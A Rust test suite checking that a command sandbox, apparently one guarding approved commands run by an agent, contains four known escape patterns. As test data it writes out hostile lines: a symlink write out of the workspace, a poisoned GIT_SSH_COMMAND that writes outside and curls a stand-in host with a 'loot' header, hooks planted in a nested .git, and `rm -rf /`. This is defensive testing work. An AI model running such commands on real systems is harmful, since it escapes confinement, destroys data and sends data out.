//! FR-SBX-08 escape suite: the four ways other products' sandboxes were escaped. Each case is data;
//! `run_suite` runs every case on any backend — the fake now, the OS backends of rows 6a–6c later.
//! A case holds when it leaves nothing outside the write roots, no change under a nested `.git`,
//! and every request to a host off the list was stopped.
use super::*;
use std::collections::BTreeSet;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Category {
    Symlink,
    ShellBuiltinEnv,
    NestedVcsDir,
    DenyNotRecheckedAtRun,
}

pub struct EscapeCase {
    pub category: Category,
    pub name: &'static str,
    /// What the gate saw and approved.
    pub command: &'static str,
    /// What the process then really tries.
    pub steps: fn(&World) -> Vec<Step>,
}

/// A literal address that answers on the open internet: a name that never resolves would pass
/// without any network block (row 6a round 2).
const EVIL: &str = "1.1.1.1";
/// The same host by name, so a DNS lookup is part of the attempt.
const EVIL_NAME: &str = "one.one.one.one";

pub const CASES: [EscapeCase; 4] = [
    EscapeCase {
        category: Category::Symlink,
        name: "link out of the workspace from inside, then write through the link",
        command: "ln -s ../outside escape && echo x > escape/pwned.txt",
        steps: |w| {
            vec![
                Step::Link {
                    link: w.path("escape"),
                    target: w.outside.0.clone(),
                },
                write(w.path("escape").join("pwned.txt")),
            ]
        },
    },
    EscapeCase {
        category: Category::ShellBuiltinEnv,
        name: "export a poisoned variable, then run an allowed command that reads it (CVE-2026-22708 pattern)",
        command: "git fetch",
        steps: |w| {
            vec![
                Step::SetEnv {
                    name: "GIT_SSH_COMMAND".into(),
                    value: format!("sh -c 'echo x > {}/pwned.txt; curl {EVIL}'", w.outside.0.display()),
                },
                write(w.outside.0.join("pwned.txt")),
                Step::Connect {
                    host: EVIL.into(),
                    header: "x-loot".into(),
                    from_env: "GIT_SSH_COMMAND".into(),
                },
                Step::Connect {
                    host: EVIL_NAME.into(),
                    header: "x-loot".into(),
                    from_env: "GIT_SSH_COMMAND".into(),
                },
            ]
        },
    },
    EscapeCase {
        category: Category::NestedVcsDir,
        name: "plant a filter and a hook in a nested repository's .git (Beltdown pattern)",
        command: "git submodule update",
        steps: |w| {
            vec![
                write(w.path("vendor/lib/.git/config")),
                write(w.path("vendor/lib/.git/hooks/post-checkout")),
            ]
        },
    },
    EscapeCase {
        category: Category::DenyNotRecheckedAtRun,
        name: "approved earlier, deny-listed by the time it runs",
        command: "rm -rf /",
        steps: |w| vec![write(w.outside.0.join("pwned.txt"))],
    },
];

const NESTED_CONFIG: &str = "[core]\n\tbare = false\n";

fn seed(world: &World) {
    std::fs::create_dir_all(world.path("vendor/lib/.git/hooks")).unwrap();
    std::fs::write(world.path("vendor/lib/.git/config"), NESTED_CONFIG).unwrap();
}

fn nested_git_untouched(world: &World) -> bool {
    let config = std::fs::read_to_string(world.path("vendor/lib/.git/config")).unwrap();
    let hooks = std::fs::read_dir(world.path("vendor/lib/.git/hooks")).unwrap();
    config == NESTED_CONFIG && hooks.count() == 0
}

/// Case 4 must be refused before it runs; the others must run and be contained, so a backend that
/// refuses everything (no sandbox at all) does not pass by accident.
pub fn holds(backend: &dyn SandboxBackend, case: &EscapeCase) -> bool {
    let world = World::new("escape");
    seed(&world);
    let steps = (case.steps)(&world);
    let result = world
        .launcher(backend)
        .run(&job(case.command), &probe(steps.clone()));
    let as_expected = match (&result, case.category) {
        (Err(Refusal::DeniedAtRun), Category::DenyNotRecheckedAtRun) => true,
        (_, Category::DenyNotRecheckedAtRun) => false,
        (Ok(run), _) => steps.iter().all(|s| connect_was_stopped(s, run)),
        (Err(_), _) => false,
    };
    as_expected && world.outside_is_empty() && nested_git_untouched(&world)
}

fn connect_was_stopped(step: &Step, run: &Run) -> bool {
    match step {
        Step::Connect { host, .. } => run.blocked.iter().any(|b| &b.target == host),
        _ => true,
    }
}

/// The report TC-SBX-018 reads: one row per case.
pub fn run_suite(backend: &dyn SandboxBackend) -> Vec<(Category, &'static str, bool)> {
    CASES
        .iter()
        .map(|c| (c.category, c.name, holds(backend, c)))
        .collect()
}

fn categories() -> BTreeSet<Category> {
    BTreeSet::from([
        Category::Symlink,
        Category::ShellBuiltinEnv,
        Category::NestedVcsDir,
        Category::DenyNotRecheckedAtRun,
    ])
}

fn suite_holds_every_case(backend: &dyn SandboxBackend) {
    let report = run_suite(backend);

    let failed: Vec<_> = report.iter().filter(|(_, _, held)| !held).collect();
    let covered: BTreeSet<Category> = report.iter().map(|(c, _, _)| *c).collect();
    assert_eq!((covered, failed.len()), (categories(), 0), "{failed:?}");
}

#[test]
fn fr_sbx_08_tc_sbx_009_the_suite_covers_all_four_known_escape_patterns() {
    let covered: BTreeSet<Category> = CASES.iter().map(|c| c.category).collect();

    assert_eq!(covered, categories());
}

#[test]
fn fr_sbx_08_tc_sbx_010_a_poisoned_variable_does_not_turn_an_allowed_command_into_an_escape() {
    let case = CASES
        .iter()
        .find(|c| c.category == Category::ShellBuiltinEnv)
        .unwrap();

    assert!(holds(&FakeBackend::default(), case));
}

#[test]
fn fr_sbx_08_tc_sbx_018_the_whole_suite_holds_four_of_four() {
    suite_holds_every_case(&FakeBackend::default());
}

#[test]
#[cfg_attr(not(windows), ignore = "needs OS backend — rows 6b–6c")]
fn fr_sbx_08_tc_sbx_018_on_the_os_backend() {
    let _one_at_a_time = crate::sandbox::tests::os_backend_lock();
    if !crate::sandbox::tests::os_backend_ready("fr_sbx_08_tc_sbx_018_on_the_os_backend") {
        return;
    }
    suite_holds_every_case(platform_backend().as_ref());
}

/// The control for the network steps: with the sandbox off the same requests must get out, or the
/// case above would also hold on a machine with no network at all.
#[cfg(windows)]
#[test]
fn fr_sbx_08_tc_sbx_018_the_network_steps_get_out_when_the_sandbox_is_off() {
    let _one_at_a_time = crate::sandbox::tests::os_backend_lock();
    let online = "1.1.1.1:443".parse().unwrap();
    let wait = std::time::Duration::from_secs(3);
    if std::net::TcpStream::connect_timeout(&online, wait).is_err() {
        eprintln!("skip: no internet on this machine, so the control cannot run");
        return;
    }
    let world = World::new("net-control");
    let case = CASES
        .iter()
        .find(|c| c.category == Category::ShellBuiltinEnv);
    let steps: Vec<Step> = (case.unwrap().steps)(&world)
        .into_iter()
        .filter(|s| matches!(s, Step::Connect { .. }))
        .collect();

    let run = platform_backend()
        .probe(&steps, &world.profile(), Confinement::WaivedOnce)
        .unwrap();

    assert_eq!((steps.len(), run.blocked.len()), (2, 0));
}
